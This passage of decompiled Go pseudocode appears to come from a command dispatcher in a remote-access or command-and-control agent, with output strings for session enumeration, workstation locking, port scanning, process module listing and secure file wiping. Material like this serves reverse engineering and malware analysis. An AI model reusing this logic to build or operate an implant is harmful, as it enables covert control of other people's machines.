  _2__QWORDs v3202; // 0:kr3AB0_16.16
  _2__QWORDs v3203; // 0:kr3AC0_16.16
  _2__QWORDs v3204; // 0:kr3AD0_16.16
  _2__QWORDs v3205; // 0:kr3AE0_16.16
  _2__QWORDs v3206; // 0:kr3AF0_16.16
  _2__QWORDs v3207; // 0:kr3B00_16.16
  _2__QWORDs v3208; // 0:kr3B10_16.16
  _2__QWORDs v3209; // 0:kr3B20_16.16
  _2__QWORDs v3210; // 0:kr3B30_16.16
  _2__QWORDs v3211; // 0:kr3B40_16.16
  _2__QWORDs v3212; // 0:kr3B50_16.16
  _2__QWORDs v3213; // 0:kr3B60_16.16
  _2__QWORDs v3214; // 0:kr3B70_16.16
  _2__QWORDs v3215; // 0:kr3B80_16.16
  _2__QWORDs v3216; // 0:kr3B90_16.16
  _2__QWORDs v3217; // 0:kr3BC0_16.16
  _2__QWORDs v3218; // 0:kr3BD0_16.16
  _2__QWORDs v3219; // 0:kr3BE0_16.16
  _2__QWORDs v3220; // 0:kr3BF0_16.16
  _2__QWORDs v3221; // 0:kr3C00_16.16
  _2__QWORDs v3222; // 0:kr3C10_16.16
  _2__QWORDs v3223; // 0:kr3C20_16.16
  _2__QWORDs v3224; // 0:kr3C30_16.16
  _2__QWORDs v3225; // 0:kr3C40_16.16
  _2__QWORDs v3226; // 0:kr3C50_16.16
  _2__QWORDs v3227; // 0:kr3C60_16.16
  _2__QWORDs v3228; // 0:kr3C70_16.16
  _2__QWORDs v3229; // 0:kr3C80_16.16
  _2__QWORDs v3230; // 0:kr3C90_16.16
  _2__QWORDs v3231; // 0:kr3CA0_16.16
  _2__QWORDs v3232; // 0:kr3CB0_16.16
  _2__QWORDs v3233; // 0:kr3CC0_16.16
  _2__QWORDs v3234; // 0:kr3CD0_16.16
  _2__QWORDs v3235; // 0:kr3CE0_16.16
  _2__QWORDs v3236; // 0:kr3CF0_16.16
  _2__QWORDs v3237; // 0:kr3D00_16.16
  _2__QWORDs v3238; // 0:kr3D10_16.16
  _2__QWORDs v3239; // 0:kr3D20_16.16
  _2__QWORDs v3240; // 0:kr3D30_16.16
  _2__QWORDs v3241; // 0:kr3D40_16.16
  _2__QWORDs v3242; // 0:kr3D50_16.16
  _2__QWORDs v3243; // 0:kr3D60_16.16
  _2__QWORDs v3244; // 0:kr3D70_16.16
  _2__QWORDs v3245; // 0:kr3D80_16.16
  _2__QWORDs v3246; // 0:kr3D90_16.16
  _2__QWORDs v3247; // 0:kr3DA0_16.16
  _2__QWORDs v3248; // 0:kr3DB0_16.16
  _2__QWORDs v3249; // 0:kr3DC0_16.16
  _2__QWORDs v3250; // 0:kr3DD0_16.16
  _2__QWORDs v3251; // 0:kr3DE0_16.16
  _2__QWORDs v3252; // 0:kr3DF0_16.16
  _2__QWORDs v3253; // 0:kr3E00_16.16
  _2__QWORDs v3254; // 0:kr3E10_16.16
  _2__QWORDs v3255; // 0:kr3E20_16.16
  _2__QWORDs v3256; // 0:kr3E30_16.16
  _2__QWORDs v3257; // 0:kr3E40_16.16
  _2__QWORDs v3258; // 0:kr3E50_16.16
  _2__QWORDs v3259; // 0:kr3E60_16.16
  _2__QWORDs v3260; // 0:kr3E70_16.16
  _2__QWORDs v3261; // 0:kr3E80_16.16
  _2__QWORDs v3262; // 0:kr3E90_16.16
  _2__QWORDs v3263; // 0:kr3EA0_16.16
  _2__QWORDs v3264; // 0:kr3EB0_16.16
  _2__QWORDs v3265; // 0:kr3EC0_16.16
  _2__QWORDs v3266; // 0:kr3ED0_16.16
  _2__QWORDs v3267; // 0:kr3EE0_16.16
  _2__QWORDs v3268; // 0:kr3EF0_16.16
  _2__QWORDs v3269; // 0:kr3F00_16.16
  _2__QWORDs v3270; // 0:kr3F10_16.16
  _2__QWORDs v3271; // 0:kr3F20_16.16
  _2__QWORDs v3272; // 0:kr3F30_16.16
  _2__QWORDs v3273; // 0:kr3F40_16.16
  _2__QWORDs v3274; // 0:kr3F50_16.16
  _2__QWORDs v3275; // 0:kr3F60_16.16
  _2__QWORDs v3276; // 0:kr3F70_16.16
  _2__QWORDs v3277; // 0:kr3F80_16.16
  _2__QWORDs v3278; // 0:kr3FA0_16.16
  _2__QWORDs v3279; // 0:kr3FB0_16.16
  _2__QWORDs v3280; // 0:kr3FC0_16.16
  _2__QWORDs v3281; // 0:kr3FD0_16.16
  _2__QWORDs v3282; // 0:kr3FE0_16.16
  _2__QWORDs v3283; // 0:kr3FF0_16.16
  _2__QWORDs v3284; // 0:kr4000_16.16
  _2__QWORDs v3285; // 0:kr4010_16.16
  _2__QWORDs v3286; // 0:kr4020_16.16
  _2__QWORDs v3287; // 0:kr4030_16.16
  _2__QWORDs v3288; // 0:kr4040_16.16
  _2__QWORDs v3289; // 0:kr4080_16.16
  _2__QWORDs v3290; // 0:kr4090_16.16
  _2__QWORDs v3291; // 0:kr40A0_16.16
  _2__QWORDs v3292; // 0:kr40B0_16.16
  _2__QWORDs v3293; // 0:kr40C0_16.16
  _2__QWORDs v3294; // 0:kr40D0_16.16
  _2__QWORDs v3295; // 0:kr40E0_16.16
  _2__QWORDs v3296; // 0:kr40F0_16.16
  _2__QWORDs v3297; // 0:kr4100_16.16
  _2__QWORDs v3298; // 0:kr4110_16.16
  _2__QWORDs v3299; // 0:kr4120_16.16
  _2__QWORDs v3300; // 0:kr4130_16.16
  _2__QWORDs v3301; // 0:kr4140_16.16
  _2__QWORDs v3302; // 0:kr4150_16.16
  _2__QWORDs v3303; // 0:kr4190_16.16
  _2__QWORDs v3304; // 0:kr41A0_16.16
  _2__QWORDs v3305; // 0:kr41B0_16.16
  _2__QWORDs v3306; // 0:kr41C0_16.16
  _2__QWORDs v3307; // 0:kr41D0_16.16
  _2__QWORDs v3308; // 0:kr41E0_16.16
  _2__QWORDs v3309; // 0:kr41F0_16.16
  _2__QWORDs v3310; // 0:kr4200_16.16
  _2__QWORDs v3311; // 0:kr4210_16.16
  _2__QWORDs v3312; // 0:kr4220_16.16
  _2__QWORDs v3313; // 0:kr4230_16.16
  _2__QWORDs v3314; // 0:kr4240_16.16
  _2__QWORDs v3315; // 0:kr4250_16.16
  _2__QWORDs v3316; // 0:kr4260_16.16
  _2__QWORDs v3317; // 0:kr4270_16.16
  _2__QWORDs v3318; // 0:kr4280_16.16
  _2__QWORDs v3319; // 0:kr4290_16.16
  _2__QWORDs v3320; // 0:kr42A0_16.16
  _2__QWORDs v3321; // 0:kr42B0_16.16
  _2__QWORDs v3322; // 0:kr42E0_16.16
  _2__QWORDs v3323; // 0:kr4300_16.16
  _2__QWORDs v3324; // 0:kr4310_16.16
  _2__QWORDs v3325; // 0:kr4320_16.16
  _2__QWORDs v3326; // 0:kr4330_16.16
  _2__QWORDs v3327; // 0:kr4340_16.16
  _2__QWORDs v3328; // 0:kr4350_16.16
  _2__QWORDs v3329; // 0:kr4360_16.16
  _2__QWORDs v3330; // 0:kr4370_16.16
  _2__QWORDs v3331; // 0:kr4380_16.16
  _2__QWORDs v3332; // 0:kr4390_16.16
  _2__QWORDs v3333; // 0:kr43A0_16.16
  _2__QWORDs v3334; // 0:kr43B0_16.16
  _2__QWORDs v3335; // 0:kr43C0_16.16
  _2__QWORDs v3336; // 0:kr43D0_16.16
  _2__QWORDs v3337; // 0:kr43E0_16.16
  _2__QWORDs v3338; // 0:kr43F0_16.16
  _2__QWORDs v3339; // 0:kr4400_16.16
  _2__QWORDs v3340; // 0:kr4410_16.16
  _2__QWORDs v3341; // 0:kr4420_16.16
  _2__QWORDs v3342; // 0:kr4430_16.16
  _2__QWORDs v3343; // 0:kr4440_16.16
  _2__QWORDs v3344; // 0:kr4450_16.16
  _2__QWORDs v3345; // 0:kr4460_16.16
  _2__QWORDs v3346; // 0:kr4470_16.16
  _2__QWORDs v3347; // 0:kr4480_16.16
  _2__QWORDs v3348; // 0:kr4490_16.16
  _2__QWORDs v3349; // 0:kr44A0_16.16
  _2__QWORDs v3350; // 0:kr44B0_16.16
  _2__QWORDs v3351; // 0:kr44C0_16.16
  _2__QWORDs v3352; // 0:kr44D0_16.16
  _2__QWORDs v3353; // 0:kr44E0_16.16
  _2__QWORDs v3354; // 0:kr44F0_16.16
  _2__QWORDs v3355; // 0:kr4500_16.16
  _2__QWORDs v3356; // 0:kr4510_16.16
  _2__QWORDs v3357; // 0:kr4520_16.16
  _2__QWORDs v3358; // 0:kr4530_16.16
  _2__QWORDs v3359; // 0:kr4540_16.16
  _2__QWORDs v3360; // 0:kr4550_16.16
  _2__QWORDs v3361; // 0:kr4580_16.16
  _2__QWORDs v3362; // 0:kr4590_16.16
  _2__QWORDs v3363; // 0:kr45A0_16.16
  _2__QWORDs v3364; // 0:kr45B0_16.16
  _2__QWORDs v3365; // 0:kr45E0_16.16
  _2__QWORDs v3366; // 0:kr4620_16.16
  _2__QWORDs v3367; // 0:kr4630_16.16
  _2__QWORDs v3368; // 0:kr4680_16.16
  _2__QWORDs v3369; // 0:kr4690_16.16
  _2__QWORDs v3370; // 0:kr46E0_16.16
  _2__QWORDs v3371; // 0:kr46F0_16.16
  _2__QWORDs v3372; // 0:kr4720_16.16
  _2__QWORDs v3373; // 0:kr4730_16.16
  _2__QWORDs v3374; // 0:kr4780_16.16
  _2__QWORDs v3375; // 0:kr4790_16.16
  _2__QWORDs v3376; // 0:kr47A0_16.16
  _2__QWORDs v3377; // 0:kr47B0_16.16
  _2__QWORDs v3378; // 0:kr47C0_16.16
  _2__QWORDs v3379; // 0:kr47D0_16.16
  _2__QWORDs v3380; // 0:kr47E0_16.16
  _2__QWORDs v3381; // 0:kr47F0_16.16
  _2__QWORDs v3382; // 0:kr4800_16.16
  _2__QWORDs v3383; // 0:kr4810_16.16
  _2__QWORDs v3384; // 0:kr4820_16.16
  _2__QWORDs v3385; // 0:kr4830_16.16
  _2__QWORDs v3386; // 0:kr4840_16.16
  _2__QWORDs v3387; // 0:kr4850_16.16
  _2__QWORDs v3388; // 0:kr4860_16.16
  _2__QWORDs v3389; // 0:kr4870_16.16
  _2__QWORDs v3390; // 0:kr4880_16.16
  _2__QWORDs v3391; // 0:kr4890_16.16
  _2__QWORDs v3392; // 0:kr48A0_16.16
  _2__QWORDs v3393; // 0:kr48B0_16.16
  _2__QWORDs v3394; // 0:kr4920_16.16
  _2__QWORDs v3395; // 0:kr4930_16.16
  _2__QWORDs v3396; // 0:kr4940_16.16
  _2__QWORDs v3397; // 0:kr4950_16.16
  _2__QWORDs v3398; // 0:kr4960_16.16
  _2__QWORDs v3399; // 0:kr4970_16.16
  _2__QWORDs v3400; // 0:kr4980_16.16
  _2__QWORDs v3401; // 0:kr4990_16.16
  _2__QWORDs v3402; // 0:kr49A0_16.16
  _2__QWORDs v3403; // 0:kr49B0_16.16
  _2__QWORDs v3404; // 0:kr49C0_16.16
  _2__QWORDs v3405; // 0:kr49D0_16.16
  _2__QWORDs v3406; // 0:kr49E0_16.16
  _2__QWORDs v3407; // 0:kr49F0_16.16
  _2__QWORDs v3408; // 0:kr4A00_16.16
  _2__QWORDs v3409; // 0:kr4A10_16.16
  _2__QWORDs v3410; // 0:kr4A20_16.16
  _2__QWORDs v3411; // 0:kr4A30_16.16
  _2__QWORDs v3412; // 0:kr4A40_16.16
  _2__QWORDs v3413; // 0:kr4A50_16.16
  _2__QWORDs v3414; // 0:kr4A60_16.16
  _2__QWORDs v3415; // 0:kr4A70_16.16
  _2__QWORDs v3416; // 0:kr4A80_16.16
  _2__QWORDs v3417; // 0:kr4A90_16.16
  _2__QWORDs v3418; // 0:kr4AA0_16.16
  _2__QWORDs v3419; // 0:kr4AB0_16.16
  _2__QWORDs v3420; // 0:kr4AC0_16.16
  _2__QWORDs v3421; // 0:kr4AD0_16.16
  _2__QWORDs v3422; // 0:kr4AE0_16.16
  _2__QWORDs v3423; // 0:kr4AF0_16.16
  _2__QWORDs v3424; // 0:kr4B00_16.16
  _2__QWORDs v3425; // 0:kr4B10_16.16
  _2__QWORDs v3426; // 0:kr4B20_16.16
  _2__QWORDs v3427; // 0:kr4B30_16.16
  _2__QWORDs v3428; // 0:kr4B40_16.16
  _2__QWORDs v3429; // 0:kr4B50_16.16
  _2__QWORDs v3430; // 0:kr4B60_16.16
  _2__QWORDs v3431; // 0:kr4B70_16.16
  _2__QWORDs v3432; // 0:kr4B80_16.16
  _2__QWORDs v3433; // 0:kr4B90_16.16
  _2__QWORDs v3434; // 0:kr4BA0_16.16
  _2__QWORDs v3435; // 0:kr4BB0_16.16
  __QWORD__BYTE v3436; // 0:kr4BC0_16.16
  _2__QWORDs v3437; // 0:kr4BD0_16.16
  _2__QWORDs v3438; // 0:kr4BE0_16.16
  _2__QWORDs v3439; // 0:kr4BF0_16.16
  _2__QWORDs v3440; // 0:kr4C00_16.16
  _2__QWORDs v3441; // 0:kr4C10_16.16
  _2__QWORDs v3442; // 0:kr4C20_16.16
  _2__QWORDs v3443; // 0:kr4C30_16.16
  _2__QWORDs v3444; // 0:kr4C40_16.16
  _2__QWORDs v3445; // 0:kr4C50_16.16
  _2__QWORDs v3446; // 0:kr4C60_16.16
  _3__QWORDs v3447; // 0:krDE0_24.24
  _3__QWORDs v3448; // 0:krE40_24.24
  _3__QWORDs v3449; // 0:kr26C0_24.24
  _3__QWORDs v3450; // 0:kr3800_24.24
  _3__QWORDs v3451; // 0:kr4560_24.24
  _3__QWORDs v3452; // 0:kr45C0_24.24
  _3__QWORDs v3453; // 0:kr4640_24.24
  _3__QWORDs v3454; // 0:kr4668_24.24
  _3__QWORDs v3455; // 0:kr46A0_24.24
  _3__QWORDs v3456; // 0:kr46C8_24.24
  _3__QWORDs v3457; // 0:kr4700_24.24
  _3__QWORDs v3458; // 0:kr4740_24.24
  _3__QWORDs v3459; // 0:kr4768_24.24
  _4__QWORDs v3460; // 0:kr580_32.32
  _4__QWORDs v3461; // 0:kr5C0_32.32
  _4__QWORDs v3462; // 0:kr660_32.32
  _4__QWORDs v3463; // 0:kr6A0_32.32
  _4__QWORDs v3464; // 0:kr780_32.32
  _4__QWORDs v3465; // 0:krEA0_32.32
  _4__QWORDs v3466; // 0:krF80_32.32
  _4__QWORDs v3467; // 0:kr1C00_32.32
  _4__QWORDs v3468; // 0:kr36A0_32.32
  _4__QWORDs v3469; // 0:kr4060_32.32
  _4__QWORDs File; // 0:kr48C0_32.32
  __QWORD_8__DWORDs v3471; // 0:kr45F0_40.40
  _2__QWORDs result; // 0:rax.8,8:rbx.8
  time.Time v3473; // 0:rax.8,8:rbx.8,16:rcx.8
  time.Time v3474; // 0:rax.8,8:rbx.8,16:rcx.8
  time.Time v3475; // 0:rax.8,8:rbx.8,16:rcx.8
  time.Time v3476; // 0:rax.8,8:rbx.8,16:rcx.8
  time.Time v3477; // 0:rax.8,8:rbx.8,16:rcx.8
  time.Time v3478; // 0:rax.8,8:rbx.8,16:rcx.8
  `[]uint8` v3479; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&retaddr < 0x29F0 || (unsigned __int64)&v1818 <= *(_QWORD *)(v9 + 16) )
  {
    v2388 = a1;
    v2390 = a2;
    v2391 = ii;
    v2393 = a4;
    v2395 = k;
    v2397 = a6;
    v2399 = a7;
    runtime.morestack_noctxt(a1);
    a1 = v2388;
    a2 = v2390;
    ii = v2391;
    a4 = v2393;
    k = v2395;
    a6 = v2397;
    a7 = v2399;
  }
  v2394 = (__int64)k;
  v2392 = (void *)a4;
  v2398 = a7;
  v2396 = a6;
  v2354 = 0;
  if ( ii > 36077 )
  {
    if ( ii <= 46033 )
    {
      if ( ii <= 40154 )
      {
        switch ( ii )
        {
          case 36537LL:
            if ( a7 <= 1 )
              goto LABEL_1046;
            v3347 = strings.Split(a6, a7, unk_90EFF0, 1);
            if ( v3347._1 == 0 )
              runtime.panicIndex(0, 0, 0);
            v1889 = v3347._1;
            v2183 = v3347._0;
            v1922 = v461;
            v2627 = runtime.concatstring3(
                      v2090,
                      "[*] Active sessions on host ",
                      28,
                      *(_QWORD *)v3347._0,
                      *(_QWORD *)(v3347._0 + 8LL),
                      &unk_84C186,
                      3);
            v1762 = v2627._0;
            a2 = v2627._1;
            v2121 = v2627._0;
            v1842 = v2627._1;
            v462 = v2183 + (((1 - v1922) >> 63) & 0x10);
            v2183 = v462;
            v463 = --v1889;
            v464 = 0;
            k = nullptr;
            a4 = 0;
            while ( v464 < v463 )
            {
              v2019 = k;
              v2271 = a4;
              v1960 = v464;
              v3348 = strings.Split(*(_QWORD *)(16 * v464 + v462), *(_QWORD *)(16 * v464 + v462 + 8), &unk_910A68, 1);
              if ( (__int64)v3348._1 >= 4 )
              {
                v2148 = (_QWORD *)v3348._0;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_911950;
                v1371 = runtime.convTstring(*(_QWORD *)v3348._0, *(_QWORD *)(v3348._0 + 8LL));
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1371;
                v2994 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                v2995 = runtime.concatstring2(0, v2271, v2019, v2994._0, v2994._1);
                v2271 = v2995._0;
                v2019 = (const char *)v2995._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_9118A0;
                v1372 = runtime.convTstring(v2148[2], v2148[3]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1372;
                v2996 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                v2997 = runtime.concatstring2(0, v2271, v2019, v2996._0, v2996._1);
                v2271 = v2997._0;
                v2019 = (const char *)v2997._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sActiveSince;
                v1373 = runtime.convTstring(v2148[4], v2148[5]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1373;
                v2998 = fmt.Sprintf("[+] %-15s: %s seconds\n", 22, &v2357, 2, 2);
                v2999 = runtime.concatstring2(0, v2271, v2019, v2998._0, v2998._1);
                v2271 = v2999._0;
                v2019 = (const char *)v2999._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sIdleSince;
                v1374 = runtime.convTstring(v2148[6], v2148[7]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1374;
                v3000 = fmt.Sprintf("[+] %-15s: %s seconds\n", 22, &v2357, 2, 2);
                v3001 = runtime.concatstring2(0, v2271, v2019, v3000._0, v3000._1);
                v1370 = v3001._0;
                v1369 = (const char *)v3001._1;
              }
              else
              {
                v1369 = v2019;
                v1370 = v2271;
              }
              v464 = v1960 + 1;
              v462 = v2183;
              v463 = v1889;
              k = v1369;
              a4 = v1370;
              v1762 = v2121;
              a2 = v1842;
            }
            if ( (__int64)k <= 1 )
            {
              v2354 = runtime.concatstring2(0, "[-] No active sessions on: ", 27, v2396, v2398);
              runtime.deferreturn(v2354._0, v2354._1, v1375, v1376, v1377, v1378, v1379, v1380, v1381);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            break;
          case 37123LL:
            v2354._0 = "[*] Workstation locked";
            v2354._1 = 22;
            runtime.deferreturn(
              (unsigned int)"[*] Workstation locked",
              a2,
              37123,
              a4,
              (_DWORD)k,
              a6,
              a7,
              (_DWORD)a8,
              a9);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          case 37349LL:
            if ( a7 <= 1 )
              goto LABEL_1046;
            v3344 = strings.Split(a6, a7, unk_90EFF0, 1);
            if ( v3344._1 == 0 )
              runtime.panicIndex(0, 0, 0);
            v1896 = v3344._1;
            v2191 = v3344._0;
            v1927 = v465;
            v3345 = strings.Split(*(_QWORD *)v3344._0, *(_QWORD *)(v3344._0 + 8LL), &unk_910A68, 1);
            if ( v3345._1 == 0 )
              runtime.panicIndex(0, 0, 0);
            if ( *(_QWORD *)(v3345._0 + 8LL) == 2 )
            {
              v466 = *(_WORD **)v3345._0;
              v467 = **(_WORD **)v3345._0;
              if ( v467 == 12593 || *v466 == 13105 )
              {
                if ( v467 == 12593 )
                {
                  memset(v2377, 0, sizeof(v2377));
                  v2377[2] = "[*] Scanning ";
                  v2377[3] = 13;
                  if ( v3345._1 <= 1u )
                    runtime.panicIndex(1, v3345._1, 1);
                  v468 = *(_QWORD *)(v3345._0 + 16LL);
                  v2377[5] = *(_QWORD *)(v3345._0 + 24LL);
                  v2377[4] = v468;
                  v2377[7] = 2;
                  v2377[6] = &unk_84BFCF;
                  if ( v3345._1 <= 2u )
                    runtime.panicIndex(2, v3345._1, 2);
                  v469 = *(_QWORD *)(v3345._0 + 32LL);
                  v2377[9] = *(_QWORD *)(v3345._0 + 40LL);
                  v2377[8] = v469;
                  v2377[11] = 4;
                  v2377[10] = "):\n\n";
                  v2628 = runtime.concatstrings(0, v2377, 6, 6);
                  v1763 = v2628._0;
                  v1764 = v2628._1;
                }
                else if ( *v466 == 13105 )
                {
                  if ( v3345._1 <= 1u )
                    runtime.panicIndex(1, v3345._1, 1);
                  v2629 = runtime.concatstring4(
                            0,
                            0,
                            0,
                            "[*] Scanning ",
                            13,
                            *(_QWORD *)(v3345._0 + 16LL),
                            *(_QWORD *)(v3345._0 + 24LL),
                            &unk_84C015,
                            2);
                  v1763 = v2629._0;
                  v1764 = v2629._1;
                }
                else
                {
                  v1764 = 0;
                  v1763 = 0;
                }
                v470 = v1896 - 1;
                v471 = v2191 + (((1 - v1927) >> 63) & 0x10);
                if ( v1896 - 1 > 1 )
                {
                  v1895 = v1896 - 1;
                  v2190 = v2191 + (((1 - v1927) >> 63) & 0x10);
                  v472 = 0;
                  while ( v472 < v470 )
                  {
                    v2025 = v1764;
                    v2277 = v1763;
                    v1965 = v472;
                    v3346 = strings.Split(
                              *(_QWORD *)(16 * v472 + v471),
                              *(_QWORD *)(16 * v472 + v471 + 8),
                              &unk_910A68,
                              1);
                    if ( v3346._1 == 0 )
                      runtime.panicIndex(0, 0, 0);
                    if ( *(_QWORD *)(v3346._0 + 8LL) == 2 )
                    {
                      if ( **(_WORD **)v3346._0 == 12593 )
                      {
                        v2355 = 0;
                        if ( v3346._1 <= 1u )
                          runtime.panicIndex(1, v3346._1, 1);
                        v1368 = runtime.convTstring(*(_QWORD *)(v3346._0 + 16LL), *(_QWORD *)(v3346._0 + 24LL));
                        *(_QWORD *)&v2355 = &RTYPE_string;
                        *((_QWORD *)&v2355 + 1) = v1368;
                        v2992 = fmt.Sprintf("[+] port %s/open\n", 17, &v2355, 1, 1);
                        v2993 = runtime.concatstring2(0, v2277, v2025, v2992._0, v2992._1);
                        v1763 = v2993._0;
                        v1764 = v2993._1;
                      }
                      else if ( **(_WORD **)v3346._0 == 12849 )
                      {
                        v2355 = 0;
                        if ( v3346._1 <= 1u )
                          runtime.panicIndex(1, v3346._1, 1);
                        v1367 = runtime.convTstring(*(_QWORD *)(v3346._0 + 16LL), *(_QWORD *)(v3346._0 + 24LL));
                        *(_QWORD *)&v2355 = &RTYPE_string;
                        *((_QWORD *)&v2355 + 1) = v1367;
                        v2990 = fmt.Sprintf("[+] port %s/closed\n", 19, &v2355, 1, 1);
                        v2991 = runtime.concatstring2(0, v2277, v2025, v2990._0, v2990._1);
                        v1763 = v2991._0;
                        v1764 = v2991._1;
                      }
                      else
                      {
                        v1764 = v2025;
                        v1763 = v2277;
                      }
                    }
                    else
                    {
                      v1764 = v2025;
                      v1763 = v2277;
                    }
                    v472 = v1965 + 1;
                    v470 = v1895;
                    v471 = v2190;
                  }
                }
                v2989 = runtime.concatstring2(0, v1763, v1764, "[*] Scan complete", 17);
                v1744 = (const char *)v2989._0;
                a2 = v2989._1;
              }
              else if ( *v466 == 12849 )
              {
                if ( v3345._1 <= 1u )
                  runtime.panicIndex(1, v3345._1, 1);
                v2630 = runtime.concatstring3(
                          0,
                          0,
                          0,
                          "[-] Unable to resolve ",
                          22,
                          *(_QWORD *)(v3345._0 + 16LL),
                          *(_QWORD *)(v3345._0 + 24LL));
                v1744 = (const char *)v2630._0;
                a2 = v2630._1;
              }
              else
              {
                a2 = 0;
                v1744 = nullptr;
              }
            }
            else
            {
              a2 = 0;
              v1744 = nullptr;
            }
            goto LABEL_1277;
          case 37476LL:
            if ( a7 <= 1 )
              goto LABEL_1046;
            v3342 = strings.Split(a6, a7, unk_90EFF0, 1);
            LODWORD(a2) = v3342._1;
            if ( (__int64)v3342._1 < 2 )
              goto LABEL_1046;
            v1891 = v3342._1;
            v2186 = v3342._0;
            v1924 = ii;
            v2357 = 0;
            v2358 = 0;
            v473 = runtime.convTstring(*(_QWORD *)v3342._0, *(_QWORD *)(v3342._0 + 8LL));
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = v473;
            v474 = runtime.convTstring(*(_QWORD *)(v2186 + 16), *(_QWORD *)(v2186 + 24));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v474;
            v2631 = fmt.Sprintf("[*] %s modules loaded in process '%s':\n\n", 40, &v2357, 2, 2);
            v1744 = (const char *)v2631._0;
            a2 = v2631._1;
            ii = v2186 + (((2 - v1924) >> 63) & 0x20);
            v2186 = ii;
            v475 = v1891 - 2;
            v1891 -= 2;
            k = nullptr;
            while ( (__int64)k < v475 )
            {
              v2021 = a2;
              v2273 = v1744;
              v1961 = k;
              v3343 = strings.Split(
                        *(_QWORD *)(16LL * (_QWORD)k + ii),
                        *(_QWORD *)(16LL * (_QWORD)k + ii + 8),
                        &unk_84BFBA,
                        1);
              v2233 = (_QWORD *)v3343._0;
              if ( (__int64)v3343._1 >= 4 )
              {
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_911010;
                v1363 = runtime.convTstring(*(_QWORD *)v3343._0, *(_QWORD *)(v3343._0 + 8LL));
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1363;
                v2981 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                v2982 = runtime.concatstring2(0, v2273, v2021, v2981._0, v2981._1);
                v2273 = (const char *)v2982._0;
                v2021 = v2982._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sModuleName;
                v1364 = runtime.convTstring(v2233[2], v2233[3]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1364;
                v2983 = fmt.Sprintf("  - %-15s: %s\n", 14, &v2357, 2, 2);
                v2984 = runtime.concatstring2(0, v2273, v2021, v2983._0, v2983._1);
                v2273 = (const char *)v2984._0;
                v2021 = v2984._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sCompanyName;
                v1365 = runtime.convTstring(v2233[4], v2233[5]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1365;
                v2985 = fmt.Sprintf("  - %-15s: %s\n", 14, &v2357, 2, 2);
                v2986 = runtime.concatstring2(0, v2273, v2021, v2985._0, v2985._1);
                v2273 = (const char *)v2986._0;
                v2021 = v2986._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sDescription_0;
                v1366 = runtime.convTstring(v2233[6], v2233[7]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1366;
                v2987 = fmt.Sprintf("  - %-15s: %s\n\n", 15, &v2357, 2, 2);
                v2988 = runtime.concatstring2(0, v2273, v2021, v2987._0, v2987._1);
                v1744 = (const char *)v2988._0;
                a2 = v2988._1;
              }
              else if ( (__int64)v3343._1 >= 2 )
              {
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sCompanyName;
                v1361 = runtime.convTstring(*(_QWORD *)v3343._0, *(_QWORD *)(v3343._0 + 8LL));
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1361;
                v2977 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                v2978 = runtime.concatstring2(0, v2273, v2021, v2977._0, v2977._1);
                v2273 = (const char *)v2978._0;
                v2021 = v2978._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sDescription_0;
                v1362 = runtime.convTstring(v2233[2], v2233[3]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1362;
                v2979 = fmt.Sprintf("  - %-15s: %s\n\n", 15, &v2357, 2, 2);
                v2980 = runtime.concatstring2(0, v2273, v2021, v2979._0, v2979._1);
                v1744 = (const char *)v2980._0;
                a2 = v2980._1;
              }
              else
              {
                a2 = v2021;
                v1744 = v2273;
              }
              k = v1961 + 1;
              ii = v2186;
              v475 = v1891;
            }
            goto LABEL_1277;
          case 37865LL:
            if ( a7 != 0 )
            {
              v3341 = strings.Split(a6, a7, &unk_910A68, 1);
              LODWORD(a2) = v3341._1;
              if ( (__int64)v3341._1 >= 2 )
              {
                v2632 = strings.Join(v3341._0 + 16LL, v3341._1 - 1LL, ii - 1, &unk_910A68, 1);
                v2354 = runtime.concatstring2(0, "[*] File wiped securely: ", 25, v2632._0, v2632._1);
                runtime.deferreturn(v2354._0, v2354._1, v476, v477, v478, v479, v480, v481, v482);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
